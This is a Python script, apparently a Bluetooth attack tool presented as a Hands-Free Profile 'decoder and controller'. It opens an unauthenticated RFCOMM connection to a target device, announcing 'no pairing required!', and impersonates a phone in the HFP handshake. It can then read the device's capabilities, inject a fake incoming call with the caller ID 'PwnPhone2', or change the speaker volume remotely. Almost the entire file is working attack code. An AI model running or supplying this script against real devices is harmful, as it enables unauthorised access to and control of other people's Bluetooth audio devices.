#!/usr/bin/env python3
"""Human-readable HFP (Hands-Free Profile) capability decoder & controller."""
import os
import socket
import subprocess
import sys
import time

BRSF_FLAGS = [
    (1 << 0, "Echo Cancellation / Noise Reduction"),
    (1 << 1, "Call Waiting & 3-Way Calling"),
    (1 << 2, "Caller ID Display (CLIP)"),
    (1 << 3, "Voice Assistant Trigger (Siri/Google)"),
    (1 << 4, "Remote Speaker/Mic Volume Control"),
    (1 << 5, "Enhanced Call Status"),
    (1 << 6, "Enhanced Call Control"),
    (1 << 7, "Codec Negotiation (Wideband Audio)"),
]


def ensure_hci0():
    if not os.path.exists("/sys/class/bluetooth/hci0"):
        print("[*] Starting internal Bluetooth (hci0)...")
        subprocess.run(["bt-on"], check=False)


def find_hfp_channel(mac):
    try:
        sdp = subprocess.run(["sdptool", "browse", mac], capture_output=True, text=True, timeout=10)
        in_hfp = False
        for line in sdp.stdout.splitlines():
            s = line.strip()
            if "Handsfree" in s or "Hands-Free" in s:
                in_hfp = True
            elif in_hfp and s.startswith("Channel:"):
                return int(s.split(":", 1)[1].strip())
    except Exception:
        pass
    return 0


def connect_hfp(mac, ch):
    tries = [ch] if ch > 0 else [4, 1, 2, 3, 5, 6]
    for c in tries:
        sock = socket.socket(socket.AF_BLUETOOTH, socket.SOCK_STREAM, socket.BTPROTO_RFCOMM)
        sock.settimeout(2.5)
        try:
            sock.connect((mac, c))
            return sock, c
        except OSError:
            sock.close()
    return None, None


def do_slc_handshake(sock):
    sock.settimeout(4)
    first = sock.recv(1024)
    brsf_val = None
    if b"BRSF=" in first:
        try:
            part = first.decode(errors="ignore").split("BRSF=", 1)[1].split("\r")[0].strip()
            brsf_val = int(part)
        except Exception:
            pass
    if b"BRSF" not in first:
        return None, [first.decode(errors="ignore").strip()]

    sock.send(b"\r\n+BRSF: 271\r\n\r\nOK\r\n")
    cind = b'\r\n+CIND: ("service",(0,1)),("call",(0,1)),("callsetup",(0,3))\r\n\r\nOK\r\n'
    cmds = []
    for _ in range(7):
        try:
            m = sock.recv(1024)
        except Exception:
            break
        if not m:
            break
        txt = m.decode(errors="ignore").strip()
        cmds.append(txt)
        if b"CIND=?" in m:
            sock.send(cind)
        elif b"CIND?" in m:
            sock.send(b"\r\n+CIND: 1,0,0\r\n\r\nOK\r\n")
        else:
            sock.send(b"\r\nOK\r\n")
    return brsf_val, cmds


def main():
    if len(sys.argv) < 2:
        print("usage: bt-hfp-probe.py <BD_ADDR> [--ring [sec] | --vol <0..15>]")
        sys.exit(2)

    mac = sys.argv[1].strip()
    mode = "audit"
    arg_val = 0
    if len(sys.argv) >= 3:
        if sys.argv[2] == "--ring":
            mode = "ring"
            arg_val = int(sys.argv[3]) if len(sys.argv) > 3 else 3
        elif sys.argv[2] == "--vol":
            mode = "vol"
            arg_val = max(0, min(15, int(sys.argv[3]) if len(sys.argv) > 3 else 10))

    ensure_hci0()
    ch = find_hfp_channel(mac)
    sock, used_ch = connect_hfp(mac, ch)
    if sock is None:
        print(f"[!] Could not open Hands-Free channel on {mac}.")
        sys.exit(1)

    try:
        print(f"[+] Connected to {mac} on RFCOMM Channel {used_ch} (no pairing required!)")
        brsf_val, cmds = do_slc_handshake(sock)
        if brsf_val is None:
            print("[i] Device did not start a Hands-Free handshake.")
            return

        print("\n=== Device Capabilities (Decoded) ===")
        for bit, desc in BRSF_FLAGS:
            mark = "YES" if (brsf_val & bit) else "no "
            print(f"  [{mark}] {desc}")

        joined = " ".join(cmds)
        print("\n=== Control Features Active ===")
        if "CLIP=1" in joined:
            print("  • Caller ID Alerts: Device accepts incoming call & caller name/number")
        if "CMER" in joined:
            print("  • Event Notifications: Device listens for ring/call state changes")
        if brsf_val & (1 << 4):
            print("  • Volume Control: Device accepts remote speaker volume (0-15)")

        if mode == "ring":
            secs = max(1, min(10, arg_val))
            print(f"\n[*] Sending {secs}s incoming-call Ring Alert to speaker...")
            sock.send(b'\r\n+CIEV: 3,1\r\n\r\nRING\r\n\r\n+CLIP: "PwnPhone2",129\r\n')
            time.sleep(secs)
            sock.send(b"\r\n+CIEV: 3,0\r\n")
            print("[+] Ring Alert finished & cleared.")
        elif mode == "vol":
            print(f"\n[*] Setting speaker HFP volume to {arg_val}/15...")
            sock.send(f"\r\n+VGS: {arg_val}\r\n".encode())
            time.sleep(0.5)
            print("[+] Volume command sent.")
    finally:
        sock.close()


if __name__ == "__main__":
    main()
